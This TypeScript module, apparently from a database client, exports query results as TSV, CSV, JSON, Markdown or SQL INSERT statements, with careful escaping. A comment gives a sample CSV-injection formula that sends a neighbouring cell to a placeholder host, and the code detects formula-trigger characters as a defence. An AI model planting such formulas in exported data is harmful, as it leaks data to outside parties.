// Turning a result selection into text.
//
// The awkward bit throughout is NULL. overdb goes to some trouble to keep
// NULL and '' visually distinct in the grid, and most export formats have
// no way to preserve that: a CSV field is empty either way. Rather than
// pick silently, each format states what it does, and the CSV/TSV writers
// take `nullAs` so the caller can choose to be explicit.

import type { Cell, ColumnMeta, Engine } from './types';

export type ExportFormat = 'tsv' | 'csv' | 'json' | 'markdown' | 'insert';

export interface ExportOptions {
  /// Include a header row. Meaningless for json and insert.
  headers?: boolean;
  /// Text substituted for SQL NULL in tsv/csv. Empty string is the common
  /// convention and loses the NULL/'' distinction; 'NULL' or '\\N' keeps it.
  nullAs?: string;
  /// Table name for INSERT output. Falls back to the columns' source table.
  table?: string;
  /// Whose SQL the INSERT output is written in. MySQL reads a backslash in a
  /// string as an escape and quotes names with backticks; Postgres and
  /// SQLite do neither. Postgres when not given.
  engine?: Engine;
  /// Defuse csv cells a spreadsheet would run as a formula; see
  /// spreadsheetSafe. Off unless asked for, and only ever applied to csv:
  /// it is for a CSV FILE, which is opened by double-clicking it into a
  /// spreadsheet. A clipboard copy is pasted somewhere the person chose,
  /// often an editor or another query, and there a prefixed `'-x` is just
  /// a corrupted value.
  neutralizeFormulas?: boolean;
}

/// The renderer is sandboxed with no Node globals, so this module — which
/// runs there — must not touch Buffer.
function b64ToHex(b64: string): string {
  const bin = atob(b64);
  let hex = '';
  for (let i = 0; i < bin.length; i++) hex += bin.charCodeAt(i).toString(16).padStart(2, '0');
  return hex;
}

function plain(value: Cell, nullAs: string): string {
  if (value === null) return nullAs;
  if (typeof value === 'object' && '__bin' in value) {
    return `0x${b64ToHex(value.b64)}`;
  }
  return String(value);
}

/// A cell a spreadsheet would read as a formula, made into text.
///
/// Excel, Numbers and Sheets all evaluate a cell that opens with `=`, `+`,
/// `-` or `@` — and a tab or carriage return ahead of one of those, which
/// they skip. A value in a database is whatever someone typed into a form,
/// so `=HYPERLINK("https://acme.example/?"&A1, "click")` in a name column
/// becomes a live link that sends the neighbouring cell somewhere when the
/// export is opened. A leading apostrophe is the spreadsheets' own "this is
/// text" mark. Numbers are left alone: `-5`, `+1,234.50` and `-.5e3` are
/// not formulas, and prefixing every negative number would break the column
/// it came from. The test for a number is strict, a whole-value match and
/// finite once the thousands separators are gone, so `-1+cmd` is not one.
export function spreadsheetSafe(text: string): string {
  if (!/^[=+\-@\t\r]/.test(text)) return text;
  if (STRICT_NUMBER.test(text) && Number.isFinite(Number(text.replace(/,/g, '')))) return text;
  return `'${text}`;
}

/// A sign, digits (optionally grouped by commas in threes), an optional
/// decimal part, an optional exponent. Nothing else, start to end.
const STRICT_NUMBER = /^[-+]?(?:(?:\d{1,3}(?:,\d{3})+|\d+)(?:\.\d*)?|\.\d+)(?:[eE][-+]?\d+)?$/;

/// RFC 4180: quote when the field contains a delimiter, a quote, or a
/// newline, and escape quotes by doubling.
function csvField(text: string, delimiter: string): string {
  if (text.includes(delimiter) || text.includes('"') || /[\r\n]/.test(text)) {
    return `"${text.replace(/"/g, '""')}"`;
  }
  return text;
}

/// A name, quoted the way this engine quotes names, with the quote doubled
/// inside it. Source column names come from the catalog, and a catalog name
/// can hold a space, a quote or a parenthesis as easily as a letter.
export function quoteIdentifier(name: string, engine: Engine = 'postgres'): string {
  if (engine === 'mysql') return `\`${name.replace(/`/g, '``')}\``;
  return `"${name.replace(/"/g, '""')}"`;
}

export function sqlLiteral(value: Cell, column: ColumnMeta, engine: Engine = 'postgres'): string {
  if (value === null) return 'NULL';
  if (typeof value === 'object' && '__bin' in value) {
    // X'…' is a bit string to Postgres, not bytea; '\x…' is bytea's own
    // input form (standard strings, so the backslash is literal).
    if (engine === 'postgres') return `'\\x${b64ToHex(value.b64)}'`;
    return `X'${b64ToHex(value.b64)}'`;
  }
  if (typeof value === 'boolean') return value ? 'TRUE' : 'FALSE';
  const numeric =
    column.kind === 'int' || column.kind === 'bigint' ||
    column.kind === 'float' || column.kind === 'decimal';
  // Numbers are emitted unquoted, but only when they actually look like
  // numbers — a decimal column holding 'NaN' must not become bare NaN.
  if (numeric && typeof value !== 'object' && /^-?\d+(\.\d+)?([eE][-+]?\d+)?$/.test(String(value))) {
    return String(value);
  }
  // MySQL reads `\` inside a string as an escape, so a value ending in a
  // backslash escapes the closing quote and everything after it in the
  // file becomes part of the statement. Doubling backslashes there is what
  // keeps the literal one literal. Postgres (standard_conforming_strings,
  // the default since 9.1) and SQLite take a backslash as itself, and
  // doubling it would change the data.
  const text = engine === 'mysql' ? String(value).replace(/\\/g, '\\\\') : String(value);
  return `'${text.replace(/'/g, "''")}'`;
}

function rowObjects(columns: ColumnMeta[], rows: Cell[][]): Array<Record<string, unknown>> {
  return rows.map((row) => {
    const o: Record<string, unknown> = {};
    columns.forEach((c, i) => {
      const v = row[i];
      o[c.name] = v !== null && typeof v === 'object' && '__bin' in v
        ? { base64: v.b64, byteLength: v.byteLength, truncated: v.truncated }
        : v;
    });
    return o;
  });
}

/// Every result tab of a batch, in one file.
///
/// `lines` writes each row's values as they are, tab-separated, one row per
/// line, no headers and no quoting: a one-column result that is already a
/// line of JSON comes out as NDJSON, byte for byte. That is what makes it
/// useful and also what makes it unsafe for arbitrary text — a value with a
/// newline in it becomes two lines. NULL is an empty field.
///
/// `json` keeps every statement apart, with its columns, its rows as
/// objects (NULL preserved), and whether it finished or was cut off.
///
/// Tabs that returned no grid (a write, an error) contribute no lines.
export type ExportAllFormat = 'lines' | 'json';

export interface ExportableTab {
  sql: string;
  status: string;
  columns: ColumnMeta[];
  rows: Cell[][];
  truncated: boolean;
  error: string | null;
}

export function exportAllResults(tabs: ExportableTab[], format: ExportAllFormat): string {
  if (format === 'json') {
    return JSON.stringify(
      tabs.map((t) => ({
        statement: t.sql.trim(),
        status: t.status,
        ...(t.error ? { error: t.error } : {}),
        truncated: t.truncated,
        columns: t.columns.map((c) => c.name),
        rows: rowObjects(t.columns, t.rows),
      })),
      null,
      2,
    );
  }
  const lines: string[] = [];
  for (const t of tabs) {
    if (t.columns.length === 0) continue;
    for (const row of t.rows) lines.push(row.map((v) => plain(v, '')).join('\t'));
  }
  return lines.length ? `${lines.join('\n')}\n` : '';
}

export function formatRows(
  columns: ColumnMeta[],
  rows: Cell[][],
  format: ExportFormat,
  options: ExportOptions = {},
): string {
  const { headers = true, nullAs = '', engine = 'postgres', neutralizeFormulas = false } = options;

  switch (format) {
    case 'tsv':
    case 'csv': {
      const delimiter = format === 'csv' ? ',' : '\t';
      // Headers too: a column alias is as much user text as a value. TSV is
      // the grid's clipboard format, so it is never touched.
      const defuse = neutralizeFormulas && format === 'csv';
      const field = (text: string) => csvField(defuse ? spreadsheetSafe(text) : text, delimiter);
      const lines: string[] = [];
      if (headers) {
        lines.push(columns.map((c) => field(c.name)).join(delimiter));
      }
      for (const row of rows) {
        lines.push(row.map((v) => field(plain(v, nullAs))).join(delimiter));
      }
      return lines.join('\n');
    }

    case 'json': {
      // The only format that preserves NULL exactly, which is worth saying
      // out loud in the UI when someone is exporting to compare results.
      return JSON.stringify(rowObjects(columns, rows), null, 2);
    }

    case 'markdown': {
      const head = `| ${columns.map((c) => c.name).join(' | ')} |`;
      const rule = `| ${columns.map(() => '---').join(' | ')} |`;
      const body = rows.map(
        // Backslashes first. Escaping only the pipe turns a value that
        // already ends in `\` into `\\|` — an escaped backslash followed
        // by a live separator — and the row splits into one cell too many.
        (row) =>
          `| ${row
            .map((v) => plain(v, nullAs || 'NULL').replace(/\\/g, '\\\\').replace(/\|/g, '\\|'))
            .join(' | ')} |`,
      );
      return [head, rule, ...body].join('\n');
    }

    case 'insert': {
      const target = insertTarget(columns);
      if (!target.ok) {
        // Emitting something syntactically valid but semantically nonsense
        // is worse than emitting nothing: it looks runnable. A joined result
        // is not a row of any one table, and aliases are not column names.
        return `-- Cannot build INSERT statements from this selection.\n-- ${target.reason}`;
      }
      // The SOURCE column names, not the display names. `pw.id AS
      // panel_widget_id` must insert into `id`; there is no
      // `panel_widget_id` column on any table.
      const names = columns.map((c) => quoteIdentifier(c.sourceTable!.column, engine)).join(', ');
      const table = quoteIdentifier(target.table, engine);
      return rows
        .map(
          (row) =>
            `insert into ${table} (${names}) values (${row
              .map((v, i) => sqlLiteral(v, columns[i], engine))
              .join(', ')});`,
        )
        .join('\n');
    }
  }
}

/// An INSERT is only well-defined when every selected column comes from the
/// SAME table. A join produces a row that belongs to no single table, and an
/// expression column belongs to nothing at all — in both cases there is no
/// honest statement to generate.
export function insertTarget(
  columns: ColumnMeta[],
): { ok: true; table: string } | { ok: false; reason: string } {
  if (columns.length === 0) return { ok: false, reason: 'No columns selected.' };

  const unsourced = columns.filter((c) => !c.sourceTable);
  if (unsourced.length > 0) {
    return {
      ok: false,
      reason: `${unsourced.map((c) => c.name).join(', ')} ${
        unsourced.length === 1 ? 'is' : 'are'
      } computed, so ${unsourced.length === 1 ? 'it belongs' : 'they belong'} to no table.`,
    };
  }

  const tables = [...new Set(columns.map((c) => c.sourceTable!.table))];
  if (tables.length > 1) {
    return {
      ok: false,
      reason: `The selected columns come from ${tables.length} tables (${tables.join(
        ', ',
      )}). Select columns from one table to build an INSERT.`,
    };
  }
  return { ok: true, table: tables[0] };
}

/// What each format does with NULL, for the UI to show rather than make
/// the user discover by pasting somewhere and finding out.
export function nullBehaviour(format: ExportFormat): string {
  switch (format) {
    case 'json':
      return 'NULL is preserved exactly.';
    case 'insert':
      return 'NULL becomes the NULL keyword.';
    case 'markdown':
      return 'NULL is written as the text NULL.';
    default:
      return "NULL becomes an empty field — indistinguishable from ''.";
  }
}
